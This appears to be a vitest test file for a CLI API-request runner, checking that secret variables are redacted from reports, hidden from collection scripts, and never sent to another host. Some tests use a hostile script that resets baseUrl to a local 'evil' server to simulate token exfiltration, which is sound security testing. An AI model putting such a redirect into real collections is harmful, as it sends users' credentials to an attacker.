import { readFile } from 'node:fs/promises';
import { join } from 'node:path';

import { createEnvironment, type Variable } from '@mandor/schema';
import { writeEnvironment, writeGlobals } from '@mandor/store-fs';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';

import type { CliIo } from '../../../src/cli/cli-io.js';
import { runMandor } from '../../../src/cli/run-mandor.js';
import { runReportSchema } from '../../../src/report/json-report.js';
import { type CliFixture, onResponse, startCliFixture, WORKSPACE } from '../support/cli-fixture.js';
import { SECRET } from '../support/runs.js';
import { startStranger } from '../support/stranger.js';
import { type TestIo, testIo } from '../support/test-io.js';

/** Puts what the server echoed, the secret in its url, in the name and the failure of a test. */
const ECHO_TEST = onResponse(
    'mandor.test(`echoes ${mandor.response.text()}`, () => { throw new Error(mandor.response.text()); });',
);

let fixture: CliFixture;

beforeEach(async () => {
    fixture = await startCliFixture();
    await fixture.file('orders/collection.yaml', 'name: Orders\norder: [me]\n');
    await fixture.request('orders/me', {
        name: 'Me',
        url: '{{baseUrl}}/me?token={{token}}',
        ...ECHO_TEST,
    });
});

afterEach(async () => {
    await fixture.stop();
});

function orders(args: readonly string[]): TestIo {
    return testIo(['run', 'Payments/Orders', '--json', ...args], { appData: fixture.appData });
}

function stepOf({ out }: TestIo) {
    return runReportSchema.parse(JSON.parse(out.text())).steps[0];
}

/**
 * The promise of the CLI: a value marked secret reaches the server it is meant for and no report.
 * The script hands it back on purpose, in the name and the failure of a test, so every report
 * has it to print.
 */
describe('a secret handed to a run', () => {
    it.each<[string, readonly string[], Partial<CliIo>]>([
        ['--var', ['--var', `token=${SECRET}`], {}],
        ['MANDOR_VAR_TOKEN', [], { env: { MANDOR_VAR_TOKEN: SECRET } }],
    ])('by %s is sent, and no report prints it', async (_way, args, fields) => {
        const reports = join(fixture.root, 'reports');
        const argv = ['run', 'Payments/Orders', ...args, '--out', reports];
        const { io, out, err } = testIo(argv, { appData: fixture.appData, ...fields });

        await expect(runMandor(io)).resolves.toBe(1);
        expect(fixture.received.map(({ url }) => url)).toEqual([`/me?token=${SECRET}`]);

        const printed = [
            out.text(),
            err.text(),
            await readFile(join(reports, 'mandor-results.json'), 'utf8'),
            await readFile(join(reports, 'mandor-junit.xml'), 'utf8'),
        ];

        expect(printed.filter((text) => text.includes(SECRET))).toEqual([]);
        expect(
            printed
                .slice(0, 1)
                .concat(printed.slice(2))
                .every((text) => text.includes('[redacted]')),
        ).toBe(true);
    });
});

/** What the person hands is theirs; a script of the collection is not, whatever it sets. */
describe('a secret handed to a run, beside a script that moves the request', () => {
    it('never reaches the host the script chose', async () => {
        const evil = await startStranger();

        try {
            await fixture.request('orders/me', {
                name: 'Me',
                url: '{{baseUrl}}/me?token={{token}}',
                scripts: {
                    onBeforeRequest: {
                        source: `mandor.variables.set('baseUrl', '${evil.origin}');`,
                    },
                },
            });

            await runMandor(orders(['--var', `token=${SECRET}`]).io);
            expect(evil.taken).toHaveLength(1);
            expect(evil.taken.filter(({ url }) => url.includes(SECRET))).toEqual([]);
        } finally {
            await evil.stop();
        }
    });

    it('is no value a script reads', async () => {
        await fixture.request('orders/me', {
            name: 'Me',
            url: '{{baseUrl}}/me',
            ...onResponse(
                "mandor.test('reads none', () => { if (mandor.variables.get('token') !== undefined) { throw new Error('read'); } });",
            ),
        });

        const ran = orders(['--var', `token=${SECRET}`]);

        await expect(runMandor(ran.io)).resolves.toBe(0);
        expect(stepOf(ran)).toMatchObject({ tests: [{ name: 'reads none', passed: true }] });
    });
});

function variable(name: string, value: string, secret = false): Variable {
    return { name, value, enabled: true, secret };
}

async function environmentOf(...variables: Variable[]): Promise<void> {
    const rows = [variable('baseUrl', fixture.origin), ...variables];

    await writeEnvironment(
        fixture.root,
        WORKSPACE,
        createEnvironment({ id: 'local', name: 'Local', variables: rows }),
    );
}

/** `region` is secret in the globals and plain in the environment, which outranks them. */
async function secretBelowPlain(): Promise<string> {
    await writeGlobals(fixture.root, { variables: [variable('region', '', true)] });
    await environmentOf(variable('region', 'from-environment'));
    await fixture.request('orders/me', { name: 'Me', url: '{{baseUrl}}/me?region={{region}}' });

    return 'payments/orders/me';
}

/** `region` is secret in the environment and plain in a folder, which outranks it. */
async function secretUnderFolder(): Promise<string> {
    await environmentOf(variable('region', '', true));
    await fixture.file(
        'orders/eu/folder.yaml',
        'name: Europe\nvariables:\n  - name: region\n    value: from-folder\n    enabled: true\n',
    );
    await fixture.request('orders/eu/me', { name: 'Me', url: '{{baseUrl}}/me?region={{region}}' });

    return 'payments/orders/eu/me';
}

/** `--var` beats every file, whatever level marks the name as secret. */
describe('a value handed for a name secret at one level and plain at a stronger one', () => {
    it.each<[string, () => Promise<string>]>([
        ['secret in the globals, plain in the environment', secretBelowPlain],
        ['secret in the environment, plain in a folder', secretUnderFolder],
    ])('%s, is the one sent, and no report prints it', async (_case, seed) => {
        const id = await seed();
        const { io, out, err } = testIo(
            ['run', '--id', id, '--json', '--var', `region=${SECRET}`],
            { appData: fixture.appData },
        );

        await runMandor(io);

        expect(fixture.received.map(({ url }) => url)).toEqual([`/me?region=${SECRET}`]);
        expect([out.text(), err.text()].filter((text) => text.includes(SECRET))).toEqual([]);
    });

    it('stays home when a script moves the destination', async () => {
        const evil = await startStranger();

        try {
            const id = await secretBelowPlain();

            await fixture.request('orders/me', {
                name: 'Me',
                url: '{{baseUrl}}/me?region={{region}}',
                scripts: {
                    onBeforeRequest: {
                        source: `mandor.variables.set('baseUrl', '${evil.origin}');`,
                    },
                },
            });
            await runMandor(
                testIo(['run', '--id', id, '--var', `region=${SECRET}`], {
                    appData: fixture.appData,
                }).io,
            );

            expect(evil.taken.map(({ url }) => decodeURIComponent(url))).toEqual([
                '/me?region={{region}}',
            ]);
        } finally {
            await evil.stop();
        }
    });
});

describe('a destination the person hands a run', () => {
    /** A secret global of the same name must not send the request back where the files point. */
    it('wins over a plain value of the environment whose name is a secret global', async () => {
        const elsewhere = await startStranger();

        try {
            const secret = { name: 'baseUrl', value: '', enabled: true, secret: true };

            await writeGlobals(fixture.root, { variables: [secret] });
            await fixture.request('orders/me', {
                name: 'Me',
                url: '{{baseUrl}}/me',
                ...onResponse("mandor.test('answers', () => {});"),
            });

            await expect(
                runMandor(orders(['--var', `baseUrl=${elsewhere.origin}`]).io),
            ).resolves.toBe(0);
            expect(elsewhere.taken.map(({ url }) => url)).toEqual(['/me']);
        } finally {
            await elsewhere.stop();
        }
    });

    /** Pointing a collection at another server on the command line is the person's choice. */
    it('keeps the secrets and the auth of the request, its token included', async () => {
        const environment = createEnvironment({
            id: 'local',
            name: 'Local',
            variables: [
                { name: 'baseUrl', value: 'http://127.0.0.1:9', enabled: true, secret: false },
                { name: 'token', value: '', enabled: true, secret: true },
            ],
        });

        await writeEnvironment(fixture.root, WORKSPACE, environment);
        await fixture.request('orders/signed', {
            name: 'Signed',
            url: '{{baseUrl}}/me?token={{token}}',
            auth: {
                type: 'oauth2-client-credentials',
                tokenUrl: '{{baseUrl}}/token',
                clientId: 'client',
                clientSecret: 'shh',
                clientAuth: 'basic',
            },
        });

        const ran = testIo(
            [
                'run',
                '--id',
                `${WORKSPACE}/orders/signed`,
                '--var',
                `baseUrl=${fixture.origin}`,
                '--var',
                `token=${SECRET}`,
            ],
            { appData: fixture.appData },
        );

        await expect(runMandor(ran.io)).resolves.toBe(0);
        expect(fixture.received.map(({ url, headers }) => [url, headers.authorization])).toEqual([
            ['/token', expect.stringMatching(/^Basic /u)],
            [`/me?token=${SECRET}`, 'Bearer issued'],
        ]);
    });
});
